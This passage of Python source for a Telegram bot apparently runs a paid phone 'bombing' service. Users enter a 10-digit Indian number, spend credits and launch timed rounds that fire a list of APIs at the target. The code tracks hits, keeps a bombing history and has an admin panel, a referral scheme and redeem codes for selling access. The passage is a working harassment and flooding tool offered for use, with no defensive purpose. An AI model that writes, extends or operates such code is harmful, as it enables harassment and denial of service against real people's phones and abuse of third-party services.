        f"{PARTY} <b>ʀᴇᴅᴇᴇᴍ sᴜᴄᴄᴇssꜰᴜʟ!</b>\n{LINE}\n"
        f"{GIFT} <b>+{credits} ᴄʀᴇᴅɪᴛs</b> ᴀᴅᴅᴇᴅ!\n"
        f"{GIFT} ᴛᴏᴛᴀʟ ᴄʀᴇᴅɪᴛs: <code>{bal}</code>"
    ))


# ══════════════════════════════════════════════════════════════
#  BOMBING HISTORY
# ══════════════════════════════════════════════════════════════

def _fmt_history(rows):
    if not rows:
        return f"{BLOCK} ᴀʙʜɪ ᴋᴏɪ ʜɪsᴛᴏʀʏ ɴᴀʜɪ ʜᴀɪ.\n\nPehle bomb karo! 💣"
    lines = []
    for i, r in enumerate(rows, 1):
        target, rounds, hits, dur, status, bombed_at = r
        date = str(bombed_at)[:16]
        icon = PARTY if status == "done" else BLOCK
        lines.append(
            f"{i}. {icon} <code>{target}</code>\n"
            f"   {LIGHTNING} ʀᴏᴜɴᴅs: <b>{rounds}</b>  {GREEN_DOT} ʜɪᴛs: <b>{hits}</b>\n"
            f"   {CLOCK} {int(dur//60)}m {int(dur%60)}s  |  {date}"
        )
    return "\n\n".join(lines)


async def history_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2 = update.callback_query
    await q2.answer()
    rows = await db_get_history(update.effective_user.id, limit=10)
    kb   = _kb([[_btn("ʜᴏᴍᴇ", callback="back_start", style="primary",
                      emoji_id="5967822972931542886")]])
    await _edit(q2, q(
        f"📜 <b>ʙᴏᴍʙɪɴɢ ʜɪsᴛᴏʀʏ</b> (ʟᴀsᴛ 10)\n{LINE}\n\n"
        + _fmt_history(rows)
    ), kb)


async def history_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await is_authorized(update, context):
        return
    if await check_dm_lock(update):
        return
    rows = await db_get_history(update.effective_user.id, limit=10)
    kb   = _kb([[_btn("ʜᴏᴍᴇ", callback="back_start", style="primary",
                      emoji_id="5967822972931542886")]])
    await update.message.reply_html(
        f"📜 <b>ʙᴏᴍʙɪɴɢ ʜɪsᴛᴏʀʏ</b> (ʟᴀsᴛ 10)\n{LINE}\n\n"
        + _fmt_history(rows),
        reply_markup=kb
    )


# ══════════════════════════════════════════════════════════════
#  NO-CREDITS MESSAGE
# ══════════════════════════════════════════════════════════════

async def send_no_credits(bot, chat_id, uid):
    me       = await bot.get_me()
    ref_link = f"https://t.me/{me.username}?start=ref_{uid}"
    kb = _kb([
        [_btn("ʙᴜʏ ᴄʀᴇᴅɪᴛs", url=await db_get_setting("developer_link", DEVELOPER_LINK), style="primary")],
        [_btn("ʀᴇꜰᴇʀ & ᴇᴀʀɴ +" + await db_get_setting("referral_bonus", "3"), url=ref_link, style="success",
              emoji_id="5449800250032143374")],
        [_btn("ʜᴏᴍᴇ", callback="back_start", style="primary", emoji_id="5967822972931542886")],
    ])
    await _send(bot, chat_id, q(
        f"{BLOCK} <b>ᴄʀᴇᴅɪᴛs ᴇxʜᴀᴜsᴛᴇᴅ!</b>\n{LINE}\n\n"
        f"{LIGHTNING} 0 ᴄʀᴇᴅɪᴛs ʟᴇꜰᴛ.\n\n"
        f"{GIFT} <b>ᴇᴀʀɴ ꜰʀᴇᴇ:</b>\n"
        f"  {GREEN_DOT} ʀᴇꜰᴇʀ ꜰʀɪᴇɴᴅ = <b>+{await db_get_setting('referral_bonus', '3')} ᴄʀᴇᴅɪᴛs</b>\n\n"
        f"💳 <b>ʙᴜʏ ᴄʀᴇᴅɪᴛs:</b>\n"
        f"  {LINK} {await db_get_setting('owner_username', OWNER_USERNAME)}\n\n"
        f"{LINK} ʀᴇꜰ ʟɪɴᴋ:\n<code>{ref_link}</code>"
    ), kb)


# ══════════════════════════════════════════════════════════════
#  BOMB FLOW  (entry → target → count → launch)
# ══════════════════════════════════════════════════════════════

async def bomb_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2   = update.callback_query
    await q2.answer()
    user = update.effective_user

    if not await is_authorized(update, context):
        return ConversationHandler.END

    if user.id in active_bombs:
        await _edit(q2, q(
            f"{LIGHTNING} <b>ʙᴏᴍʙ ᴀʟʀᴇᴀᴅʏ ʀᴜɴɴɪɴɢ!</b>\n"
            f"{CLOCK} ᴛᴀᴘ ʙᴜᴛᴛᴏɴ ᴛᴏ sᴛᴏᴘ."
        ), _STOP_KB)
        return ConversationHandler.END

    credits = await db_get_credits(user.id)
    if credits <= 0:
        await send_no_credits(context.bot, user.id, user.id)
        return ConversationHandler.END

    await _edit(q2, q(
        f"{ROCKET} <b>ᴍᴜʟᴛɪ ʙᴏᴍʙᴇʀ</b> {SPARKLE}\n{LINE}\n\n"
        f"{LIGHTNING} <b>{len(BOMB_APIS)} ᴀᴘɪs</b> ꜰɪʀᴇᴅ ᴘᴇʀ ʀᴏᴜɴᴅ\n"
        f"{GIFT} ᴄʀᴇᴅɪᴛs: <code>{credits}</code>  "
        f"{CLOCK} 1 ᴄʀᴇᴅɪᴛ = {await db_get_setting('minutes_per_credit', '10')} ᴍɪɴ\n\n"
        f"{PENCIL} <b>ᴇɴᴛᴇʀ 10-ᴅɪɢɪᴛ ɴᴜᴍʙᴇʀ</b> (ɴᴏ +91):\n"
        f"<code>Example: 9876543210</code>\n\n"
        f"/cancel ᴛᴏ ᴀʙᴏʀᴛ"
    ))
    return AWAIT_TARGET


async def bomb_get_target(update: Update, context: ContextTypes.DEFAULT_TYPE):
    num = parse_phone(update.message.text.strip())
    if not num:
        await _reply(update.message, q(
            f"{BLOCK} <b>ɪɴᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ!</b>\n\n"
            f"{PENCIL} 10-ᴅɪɢɪᴛ ᴏɴʟʏ:\n<code>Example: 9876543210</code>"
        ))
        return AWAIT_TARGET

    context.user_data["target"]  = num
    credits  = await db_get_credits(update.effective_user.id)
    max_cred = min(credits, 10)
    await _reply(update.message, q(
        f"{CHART} <b>ᴛᴀʀɢᴇᴛ:</b> <code>{num}</code> (+91{num})\n"
        f"{GIFT} <b>ᴄʀᴇᴅɪᴛs:</b> <code>{credits}</code>  "
        f"{CLOCK} 1 ᴄʀᴇᴅɪᴛ = {await db_get_setting('minutes_per_credit', '10')} ᴍɪɴ\n\n"
        f"{PENCIL} ᴇɴᴛᴇʀ ᴄʀᴇᴅɪᴛs ᴛᴏ ᴜsᴇ (1–{max_cred}):\n"
        f"/cancel ᴛᴏ ᴀʙᴏʀᴛ"
    ))
    return AWAIT_COUNT


async def bomb_get_count(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    raw  = update.message.text.strip()

    if not raw.isdigit() or int(raw) < 1:
        await _reply(update.message, q(f"{BLOCK} ᴇɴᴛᴇʀ ᴀ ᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ."))
        return AWAIT_COUNT

    count   = int(raw)
    credits = await db_get_credits(user.id)

    if count > credits:
        await _reply(update.message, q(
            f"{BLOCK} ɴᴏᴛ ᴇɴᴏᴜɢʜ! ʏᴏᴜ ʜᴀᴠᴇ <code>{credits}</code>."))
        return AWAIT_COUNT
    if count > 10:
        await _reply(update.message, q(f"{BLOCK} ᴍᴀx 10 ᴄʀᴇᴅɪᴛs ᴘᴇʀ sᴇssɪᴏɴ."))
        return AWAIT_COUNT

    target    = context.user_data["target"]
    minutes_per = int(await db_get_setting("minutes_per_credit", "10"))
    total_sec = count * minutes_per * 60

    await db_set_credits(user.id, credits - count)

    status_msg = await update.message.reply_text(
        q(
            f"{ROCKET} <b>ʙᴏᴍʙ ʟᴀᴜɴᴄʜᴇᴅ!</b>\n{LINE}\n"
            f"{PHONE_E} ᴛᴀʀɢᴇᴛ: <code>{target}</code> (+91{target})\n"
            f"{LIGHTNING} ᴀᴘɪs: <code>{len(BOMB_APIS)}</code> ᴘᴇʀ ʀᴏᴜɴᴅ\n"
            f"{GIFT} ᴄʀᴇᴅɪᴛs ᴜsᴇᴅ: <code>{count}</code>\n"
            f"{CLOCK} ᴅᴜʀᴀᴛɪᴏɴ: <code>{count * minutes_per} ᴍɪɴ</code>\n\n"
            f"<i>/stop ᴏʀ ᴛᴀᴘ ʙᴜᴛᴛᴏɴ ᴛᴏ sᴛᴏᴘ.</i>"
        ),
        parse_mode=ParseMode.HTML,
        api_kwargs={"reply_markup": _STOP_KB},
    )

    task = asyncio.create_task(_timed_bomb(
        bot=context.bot, user_id=user.id,
        chat_id=update.effective_chat.id, target=target,
        total_sec=total_sec, credits_used=count, msg_id=status_msg.message_id,
    ))
    active_bombs[user.id] = task
    return ConversationHandler.END


async def bomb_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data.clear()
    await _reply(update.message, q(f"{BLOCK} ᴄᴀɴᴄᴇʟʟᴇᴅ."))
    return ConversationHandler.END


# ══════════════════════════════════════════════════════════════
#  BOMB BACKGROUND TASK
# ══════════════════════════════════════════════════════════════

async def _timed_bomb(bot, user_id, chat_id, target, total_sec, credits_used, msg_id):
    t0        = time.time()
    hits      = misses = rounds = 0
    last_edit = 0
    stopped   = False          # True if user manually stopped

    try:
        while True:
            # ── Check stop signal first (before any await) ──────────
            if user_id in _stop_signals:
                stopped = True
                break

            elapsed   = time.time() - t0
            remaining = total_sec - elapsed
            if remaining <= 0:
                break

            res     = await run_bomb_round(target)
            hits   += res["hits"]
            misses += res["misses"]
            rounds += 1

            # Check again after the long gather ──────────────────────
            if user_id in _stop_signals:
                stopped = True
                break

            now = time.time()
            if now - last_edit >= 20:
                elapsed_now = time.time() - t0
                rem_now     = total_sec - elapsed_now
                ml = int(rem_now // 60)
                sl = int(max(rem_now % 60, 0))
                try:
                    total_calls = hits + misses
                    hit_pct = int(hits * 100 / total_calls) if total_calls else 0
                    await _edit_raw(bot, chat_id, msg_id, q(
                        f"{ROCKET} <b>ʙᴏᴍʙɪɴɢ...</b>\n{LINE}\n"
                        f"{PHONE_E} ᴛᴀʀɢᴇᴛ: <code>{target}</code>\n"
                        f"{LIGHTNING} ʀᴏᴜɴᴅs: <code>{rounds}</code>  "
                        f"{GREEN_DOT} ᴀᴘɪ ʜɪᴛs: <code>{hits}</code>\n"
                        f"{BLOCK} ꜰᴀɪʟᴇᴅ: <code>{misses}</code>  "
                        f"📶 sᴜᴄᴄᴇss: <code>{hit_pct}%</code>\n"
                        f"{CLOCK} ʟᴇꜰᴛ: <code>{ml}m {sl}s</code>\n\n"
                        f"<i>/stop ᴏʀ ᴛᴀᴘ ʙᴜᴛᴛᴏɴ ᴛᴏ sᴛᴏᴘ.</i>"
                    ), _STOP_KB)
                    last_edit = now
                except TelegramError:
                    pass

            await asyncio.sleep(BOMB_INTERVAL)

    except asyncio.CancelledError:
        stopped = True
    finally:
        _stop_signals.discard(user_id)
        active_bombs.pop(user_id, None)
        try:
            asyncio.ensure_future(call_railway_stop(target))
        except Exception:
            pass

    elapsed_total = time.time() - t0

    # ── Save to history ──────────────────────────────────────────
    try:
        await db_save_bomb(user_id, target, rounds, hits, elapsed_total,
                           "stopped" if stopped else "done")
    except Exception:
        pass

    if stopped:
        rem_cr = await db_get_credits(user_id)
        try:
            await _edit_raw(bot, chat_id, msg_id, q(
                f"{BLOCK} <b>ʙᴏᴍʙ sᴛᴏᴘᴘᴇᴅ!</b>\n{LINE}\n"
                f"{PHONE_E} ᴛᴀʀɢᴇᴛ: <code>{target}</code>\n"
                f"{LIGHTNING} ʀᴏᴜɴᴅs: <code>{rounds}</code>  "
                f"{GREEN_DOT} ʜɪᴛs: <code>{hits}</code>\n"
                f"{CLOCK} ʀᴀɴ: <code>{int(elapsed_total//60)}m {int(elapsed_total%60)}s</code>\n"
                f"{GIFT} ᴄʀᴇᴅɪᴛs ʟᴇꜰᴛ: <code>{rem_cr}</code>"
            ), _kb([[_btn("ʜᴏᴍᴇ", callback="back_start", style="primary",
                          emoji_id="5967822972931542886")]]))
        except TelegramError:
            pass
    else:
        rem_cr = await db_get_credits(user_id)
        try:
            await _edit_raw(bot, chat_id, msg_id, q(
                f"{PARTY} <b>ʙᴏᴍʙ ᴅᴏɴᴇ!</b>\n{LINE}\n"
                f"{PHONE_E} ᴛᴀʀɢᴇᴛ: <code>{target}</code>\n"
                f"{LIGHTNING} ʀᴏᴜɴᴅs: <code>{rounds}</code>  "
                f"{GREEN_DOT} ʜɪᴛs: <code>{hits}</code>\n"
                f"{CLOCK} ᴅᴜʀᴀᴛɪᴏɴ: "
                f"<code>{int(elapsed_total//60)}m {int(elapsed_total%60)}s</code>\n"
                f"{GIFT} ᴄʀᴇᴅɪᴛs ʟᴇꜰᴛ: <code>{rem_cr}</code>"
            ))
        except TelegramError:
            pass
        if rem_cr <= 0:
            await asyncio.sleep(2)
            await send_no_credits(bot, chat_id, user_id)


# ══════════════════════════════════════════════════════════════
#  STOP HANDLERS
# ══════════════════════════════════════════════════════════════

async def _do_stop(uid: int) -> bool:
    """Signal stop + cancel task. Returns True if a bomb was running."""
    task = active_bombs.get(uid)
    if task and not task.done():
        _stop_signals.add(uid)   # loop checks this between rounds
        task.cancel()            # also inject CancelledError
        await asyncio.sleep(1.5) # give the task time to exit
        return True
    return False


async def stop_bomb_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2  = update.callback_query
    await q2.answer("sᴛᴏᴘᴘɪɴɢ... ᴘʟᴇᴀsᴇ ᴡᴀɪᴛ")
    uid = update.effective_user.id
    had_bomb = await _do_stop(uid)
    if not had_bomb:
        await q2.answer("ɴᴏ ᴀᴄᴛɪᴠᴇ ʙᴏᴍʙ.", show_alert=True)


async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if await _do_stop(uid):
        creds = await db_get_credits(uid)
        await _reply(update.message, q(
            f"{BLOCK} <b>ʙᴏᴍʙ sᴛᴏᴘᴘᴇᴅ!</b>\n"
            f"{GIFT} ᴄʀᴇᴅɪᴛs ʟᴇꜰᴛ: <code>{creds}</code>"
        ), _kb([[_btn("ʜᴏᴍᴇ", callback="back_start", style="primary",
                      emoji_id="5967822972931542886")]]))
    else:
        await _reply(update.message, q(f"{CIRCLE} ɴᴏ ᴀᴄᴛɪᴠᴇ ʙᴏᴍʙ."))


# ══════════════════════════════════════════════════════════════
#  /bomb  DIRECT COMMAND
# ══════════════════════════════════════════════════════════════

async def bomb_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    Usage:
      /bomb            — interactive (asks for number then credits)
      /bomb 9876543210 — asks only for credits
      /bomb 9876543210 3 — launches immediately with 3 credits
    """
    user = update.effective_user

    if not await is_authorized(update, context):
        return ConversationHandler.END

    if await check_dm_lock(update):
        return ConversationHandler.END

    if user.id in active_bombs:
        await _reply(update.message, q(
            f"{LIGHTNING} <b>ʙᴏᴍʙ ᴀʟʀᴇᴀᴅʏ ʀᴜɴɴɪɴɢ!</b>\n"
            f"{CLOCK} ᴜsᴇ /stop ᴛᴏ sᴛᴏᴘ ɪᴛ."
        ), _STOP_KB)
        return ConversationHandler.END

    credits = await db_get_credits(user.id)
    if credits <= 0:
        await send_no_credits(context.bot, user.id, user.id)
        return ConversationHandler.END

    args = context.args

    # ── No args: start interactive flow ─────────────────────
    if not args:
        await _reply(update.message, q(
            f"{ROCKET} <b>ᴍᴜʟᴛɪ ʙᴏᴍʙᴇʀ</b> {SPARKLE}\n{LINE}\n\n"
            f"{LIGHTNING} <b>{len(BOMB_APIS)} ᴀᴘɪs</b> ꜰɪʀᴇᴅ ᴘᴇʀ ʀᴏᴜɴᴅ\n"
            f"{GIFT} ᴄʀᴇᴅɪᴛs: <code>{credits}</code>  "
            f"{CLOCK} 1 ᴄʀᴇᴅɪᴛ = {await db_get_setting('minutes_per_credit', '10')} ᴍɪɴ\n\n"
            f"{PENCIL} <b>ᴇɴᴛᴇʀ 10-ᴅɪɢɪᴛ ɴᴜᴍʙᴇʀ</b> (ɴᴏ +91):\n"
            f"<code>Example: 9876543210</code>\n\n"
            f"/cancel ᴛᴏ ᴀʙᴏʀᴛ"
        ))
        context.user_data["bomb_via_cmd"] = True
        return AWAIT_TARGET

    # ── One arg: number given, ask for credits ───────────────
    num = parse_phone(args[0])
    if not num:
        await _reply(update.message, q(
            f"{BLOCK} <b>ɪɴᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ!</b>\n\n"
            f"{PENCIL} ᴜsᴀɢᴇ: <code>/bomb 9876543210</code> ᴏʀ "
            f"<code>/bomb 9876543210 3</code>"
        ))
        return ConversationHandler.END

    if len(args) == 1:
        max_cred = min(credits, 10)
        context.user_data["target"] = num
        await _reply(update.message, q(
            f"{CHART} <b>ᴛᴀʀɢᴇᴛ:</b> <code>{num}</code> (+91{num})\n"
            f"{GIFT} <b>ᴄʀᴇᴅɪᴛs:</b> <code>{credits}</code>  "
            f"{CLOCK} 1 ᴄʀᴇᴅɪᴛ = {await db_get_setting('minutes_per_credit', '10')} ᴍɪɴ\n\n"
            f"{PENCIL} ᴇɴᴛᴇʀ ᴄʀᴇᴅɪᴛs ᴛᴏ ᴜsᴇ (1–{max_cred}):\n"
            f"/cancel ᴛᴏ ᴀʙᴏʀᴛ"
        ))
        context.user_data["bomb_via_cmd"] = True
        return AWAIT_COUNT

    # ── Two args: number + credits — launch immediately ──────
    raw_count = args[1]
    if not raw_count.isdigit() or int(raw_count) < 1:
        await _reply(update.message, q(f"{BLOCK} ɪɴᴠᴀʟɪᴅ ᴄʀᴇᴅɪᴛ ᴀᴍᴏᴜɴᴛ."))
        return ConversationHandler.END

    count = int(raw_count)
    if count > credits:
        await _reply(update.message, q(
            f"{BLOCK} ɴᴏᴛ ᴇɴᴏᴜɢʜ! ʏᴏᴜ ʜᴀᴠᴇ <code>{credits}</code>."))
        return ConversationHandler.END
    if count > 10:
        await _reply(update.message, q(f"{BLOCK} ᴍᴀx 10 ᴄʀᴇᴅɪᴛs ᴘᴇʀ sᴇssɪᴏɴ."))
        return ConversationHandler.END

    minutes_per = int(await db_get_setting("minutes_per_credit", "10"))
    total_sec = count * minutes_per * 60
    await db_set_credits(user.id, credits - count)

    status_msg = await update.message.reply_text(
        q(
            f"{ROCKET} <b>ʙᴏᴍʙ ʟᴀᴜɴᴄʜᴇᴅ!</b>\n{LINE}\n"
            f"{PHONE_E} ᴛᴀʀɢᴇᴛ: <code>{num}</code> (+91{num})\n"
            f"{LIGHTNING} ᴀᴘɪs: <code>{len(BOMB_APIS)}</code> ᴘᴇʀ ʀᴏᴜɴᴅ\n"
            f"{GIFT} ᴄʀᴇᴅɪᴛs ᴜsᴇᴅ: <code>{count}</code>\n"
            f"{CLOCK} ᴅᴜʀᴀᴛɪᴏɴ: <code>{count * minutes_per} ᴍɪɴ</code>\n\n"
            f"<i>/stop ᴏʀ ᴛᴀᴘ ʙᴜᴛᴛᴏɴ ᴛᴏ sᴛᴏᴘ.</i>"
        ),
        parse_mode=ParseMode.HTML,
        api_kwargs={"reply_markup": _STOP_KB},
    )

    task = asyncio.create_task(_timed_bomb(
        bot=context.bot, user_id=user.id,
        chat_id=update.effective_chat.id, target=num,
        total_sec=total_sec, credits_used=count, msg_id=status_msg.message_id,
    ))
    active_bombs[user.id] = task
    return ConversationHandler.END


# ══════════════════════════════════════════════════════════════
#  AUTHORIZATION CHECK
# ══════════════════════════════════════════════════════════════

async def is_authorized(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    uid = update.effective_user.id
    if await db_is_banned(uid):
        await update.effective_message.reply_text(
            q(f"{BLOCK} <b>ʏᴏᴜ ᴀʀᴇ ʙᴀɴɴᴇᴅ.</b>"), parse_mode=ParseMode.HTML)
        return False
    nj = await check_force_join(uid, context.bot)
    if nj:
        await force_join_msg(update, nj)
        return False
    return True


# ══════════════════════════════════════════════════════════════
#  ADMIN PANEL
# ══════════════════════════════════════════════════════════════

def admin_kb():
    return _kb([
        [_btn("ʙʀᴏᴀᴅᴄᴀsᴛ",    callback="adm_broadcast",    style="primary"),
         _btn("sᴛᴀᴛs",         callback="adm_stats",        style="primary")],
        [_btn("ɢɪᴠᴇ ᴄʀᴇᴅɪᴛs", callback="adm_give_credits", style="success"),
         _btn("ᴛᴀᴋᴇ ᴄʀᴇᴅɪᴛs", callback="adm_take_credits", style="danger")],
        [_btn("ᴀᴅᴅ ᴀᴅᴍɪɴ",    callback="adm_add_admin",    style="success"),
         _btn("ʀᴇᴍ ᴀᴅᴍɪɴ",   callback="adm_rm_admin",     style="danger")],
        [_btn("ᴀᴅᴅ ꜰ.ᴊᴏɪɴ",   callback="adm_add_channel",  style="success"),
         _btn("ʀᴇᴍ ꜰ.ᴊᴏɪɴ",   callback="adm_rm_channel",   style="danger")],
        [_btn("ʙᴀɴ ᴜsᴇʀ",     callback="adm_ban",          style="danger"),
         _btn("ᴜɴʙᴀɴ ᴜsᴇʀ",   callback="adm_unban",        style="success")],
        [_btn("ʟɪsᴛ ᴀᴅᴍɪɴs",   callback="adm_list_admins",  style="primary"),
         _btn("ʟɪsᴛ ᴄʜs",      callback="adm_list_channels",style="primary")],
        [_btn("📋 ᴀᴅᴅ ᴛᴀsᴋ",   callback="adm_add_task",     style="success"),
         _btn("🗑 ʀᴇᴍ ᴛᴀsᴋ",   callback="adm_rm_task",      style="danger"),
         _btn("📜 ʟɪsᴛ ᴛᴀsᴋs", callback="adm_list_tasks",   style="primary")],
        [_btn("⚙️ sᴇᴛᴛɪɴɢs",    callback="adm_settings",     style="primary")],
        [_btn("🎁 ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇs", callback="adm_redeem_codes", style="success")],
        [_btn("📊 ᴜsᴇʀ ʟɪsᴛ",    callback="adm_user_list",    style="primary"),
         _btn("📈 ᴅᴀɪʟʏ ʀᴇᴘᴏʀᴛ", callback="adm_daily_report", style="primary")],
    ])


_BACK_ADM = _kb([[_btn("ʙᴀᴄᴋ", callback="adm_back", style="primary",
                         emoji_id="5967822972931542886")]])


async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await db_is_admin(update.effective_user.id):
        await _reply(update.message, q(f"{BLOCK} ɴᴏᴛ ᴀᴜᴛʜᴏʀɪᴢᴇᴅ."))
        return
    user = update.effective_user
    await _reply(update.message, q(
        f"{GEAR} <b>ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ</b>\n{LINE}\n"
        f"{ID_CARD} <a href='tg://user?id={user.id}'>{user.full_name}</a>"
    ), admin_kb())


async def admin_panel_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q2     = update.callback_query
    await q2.answer()
    user   = update.effective_user

    if not await db_is_admin(user.id):
        await q2.answer("ᴀᴄᴄᴇss ᴅᴇɴɪᴇᴅ.", show_alert=True)
        return ConversationHandler.END

    action = q2.data

    if action == "adm_stats":
        total  = await db_user_count()
        banned = await db_banned_count()
        admins = await db_list_admins()
        chs    = await db_get_channels()
        refs   = await db_total_refs()
        owner = await db_get_setting("owner_id", str(OWNER_ID))
        await _edit(q2, q(
            f"{CHART} <b>sᴛᴀᴛɪsᴛɪᴄs</b>\n{LINE}\n"
            f"{USERS} ᴜsᴇʀs: <code>{total}</code>\n"
            f"{BLOCK} ʙᴀɴɴᴇᴅ: <code>{banned}</code>\n"
            f"{GREEN_DOT} ᴀᴄᴛɪᴠᴇ: <code>{total-banned}</code>\n"
            f"{USERS} ᴀᴅᴍɪɴs: <code>{len(admins)}</code>\n"
            f"{PIN} ꜰ.ᴊᴏɪɴ: <code>{len(chs)}</code>\n"
            f"{GIFT} ᴛᴏᴛᴀʟ ʀᴇꜰs: <code>{refs}</code>\n"
            f"{LIGHTNING} ᴀᴄᴛɪᴠᴇ ʙᴏᴍʙs: <code>{len(active_bombs)}</code>\n"
            f"{ID_CARD} ᴏᴡɴᴇʀ: <code>{owner}</code>"
        ), _BACK_ADM)
        return ConversationHandler.END

    if action == "adm_list_admins":
        admins = await db_list_admins()
        owner = await db_get_setting("owner_id", str(OWNER_ID))
        body   = f"• <a href='tg://user?id={owner}'>{await db_get_setting('owner_username', OWNER_USERNAME)}</a> (ᴏᴡɴᴇʀ)\n"
        body  += "\n".join(f"• <code>{a['user_id']}</code>" for a in admins)
        await _edit(q2, q(f"{USERS} <b>ᴀᴅᴍɪɴs</b>\n{LINE}\n{body}"), _BACK_ADM)
        return ConversationHandler.END

    if action == "adm_list_channels":
        chs  = await db_get_channels()
        body = "\n".join(f"• @{c['username']} — {c['label']}" for c in chs) or "ɴᴏɴᴇ."
        await _edit(q2, q(f"{PIN} <b>ꜰᴏʀᴄᴇ ᴊᴏɪɴ</b>\n{LINE}\n{body}"), _BACK_ADM)
        return ConversationHandler.END

    if action == "adm_list_tasks":
        tasks = await db_get_all_tasks()
        if not tasks:
            body = "ᴋᴏɪ ᴛᴀsᴋ ɴᴀʜɪ."
        else:
            body = "\n".join(
                f"• [<code>{t['id']}</code>] @{t['channel_username']} — "
                f"<b>+{t['reward_credits']} ᴄʀ</b>"
                for t in tasks
            )
        await _edit(q2, q(f"📋 <b>ᴛᴀsᴋs</b>\n{LINE}\n{body}"), _BACK_ADM)
        return ConversationHandler.END

    if action == "adm_back":
        await _edit(q2, q(
            f"{GEAR} <b>ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ</b>\n{LINE}\n"
            f"{ID_CARD} <a href='tg://user?id={user.id}'>{user.full_name}</a>"
        ), admin_kb())
        return ConversationHandler.END

    if action == "adm_user_list":
        users = await db_get_all_users()
        if not users:
            body = "ᴋᴏɪ ᴜsᴇʀ ɴᴀʜɪ."
        else:
            lines = []
            for u in users:
                name = u["full_name"] or "Unknown"
                uname = u["username"] or "None"
                lines.append(
                    f"• <code>{u['user_id']}</code> | {name[:20]} | @{uname} | "
                    f"CR: {u['credits']} | Ref: {u['referral_count']}"
                )
            body = "\n".join(lines[-50:])  # Show last 50
        await _edit(q2, q(f"{USERS} <b>ᴜsᴇʀ ʟɪsᴛ</b> (ʟᴀsᴛ 50)\n{LINE}\n{body}"), _BACK_ADM)
        return ConversationHandler.END

    if action == "adm_daily_report":
        report = await db_get_today_report()
        if not report:
            body = "ᴀᴀᴊ ᴋᴏɪ ᴀᴄᴛɪᴠɪᴛʏ ɴᴀʜɪ."
        else:
            lines = []
            for r in report:
                lines.append(
                    f"• <code>{r['user_id']}</code> | {r['full_name'] or 'Unknown'} | "
                    f"Bombs: {r['bomb_count'] or 0} | Rounds: {r['total_rounds'] or 0} | "
                    f"Hits: {r['total_hits'] or 0} | Ref: {r['referral_count']}"
                )
            body = "\n".join(lines)
        await _edit(q2, q(f"📈 <b>ᴅᴀɪʟʏ ʀᴇᴘᴏʀᴛ</b> ({time.strftime('%Y-%m-%d')})\n{LINE}\n{body}"), _BACK_ADM)
        return ConversationHandler.END

    if action == "adm_settings":
        settings = await db_get_all_settings()
        body = "⚙️ <b>ʙᴏᴛ sᴇᴛᴛɪɴɢs</b>\n" + LINE + "\n\n"
        for k, v in settings.items():
            body += f"• <code>{k}</code>: <code>{v}</code>\n"
        kb = _kb([
            [_btn("✏️ ᴇᴅɪᴛ sᴇᴛᴛɪɴɢ", callback="adm_edit_setting", style="primary")],
            [_btn("ʙᴀᴄᴋ", callback="adm_back", style="primary", emoji_id="5967822972931542886")],
        ])
        await _edit(q2, q(body), kb)
        return ConversationHandler.END

    if action == "adm_edit_setting":
        settings = await db_get_all_settings()
        kb_rows = []
        for k, v in settings.items():
            kb_rows.append([_btn(f"{k}: {v[:15] if v else 'None'}", callback=f"adm_set_{k}", style="primary")])
        kb_rows.append([_btn("ʙᴀᴄᴋ", callback="adm_settings", style="primary")])
        await _edit(q2, q(f"⚙️ <b>sᴇʟᴇᴄᴛ sᴇᴛᴛɪɴɢ ᴛᴏ ᴇᴅɪᴛ:</b>"), _kb(kb_rows))
        return ConversationHandler.END

    if action.startswith("adm_set_"):
        key = action.replace("adm_set_", "")
        context.user_data["adm_setting_key"] = key
        context.user_data["adm_state"] = AWAIT_SET_SETTING_VALUE
        await _edit(q2, q(
            f"✏️ <b>ᴇᴅɪᴛɪɴɢ:</b> <code>{key}</code>\n\n"
            f"{PENCIL} ᴇɴᴛᴇʀ ɴᴇᴡ ᴠᴀʟᴜᴇ:\n"
            f"/cancel ᴛᴏ ᴀʙᴏʀᴛ"
        ))
        return AWAIT_SET_SETTING_VALUE

    if action == "adm_redeem_codes":
        codes = await db_get_all_redeems()
        if not codes:
            body = "ᴋᴏɪ ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇ ɴᴀʜɪ."
        else:
            lines = []
            for c in codes:
                lines.append(
                    f"• <code>{c['code']}</code> | +{c['credits']} CR | "
                    f"{c['used_count']}/{c['max_uses']} used"
                )
            body = "\n".join(lines)
        kb = _kb([
            [_btn("✨ ᴄʀᴇᴀᴛᴇ ᴄᴏᴅᴇ", callback="adm_create_redeem", style="success")],
            [_btn("🗑 ᴅᴇʟᴇᴛᴇ ᴄᴏᴅᴇ", callback="adm_delete_redeem", style="danger")],
            [_btn("ʙᴀᴄᴋ", callback="adm_back", style="primary")],
        ])
        await _edit(q2, q(f"🎁 <b>ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇs</b>\n{LINE}\n{body}"), kb)
        return ConversationHandler.END

    if action == "adm_create_redeem":
        context.user_data["adm_state"] = AWAIT_REDEEM_CODE
        await _edit(q2, q(
            f"✨ <b>ᴄʀᴇᴀᴛᴇ ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇ</b>\n{LINE}\n\n"
            f"{PENCIL} ᴇɴᴛᴇʀ ᴄᴏᴅᴇ (ᴇ.ɢ. PRIME123):\n"
            f"/cancel ᴛᴏ ᴀʙᴏʀᴛ"
        ))
        return AWAIT_REDEEM_CODE

    if action == "adm_delete_redeem":
        context.user_data["adm_state"] = AWAIT_REDEEM_CODE
        await _edit(q2, q(
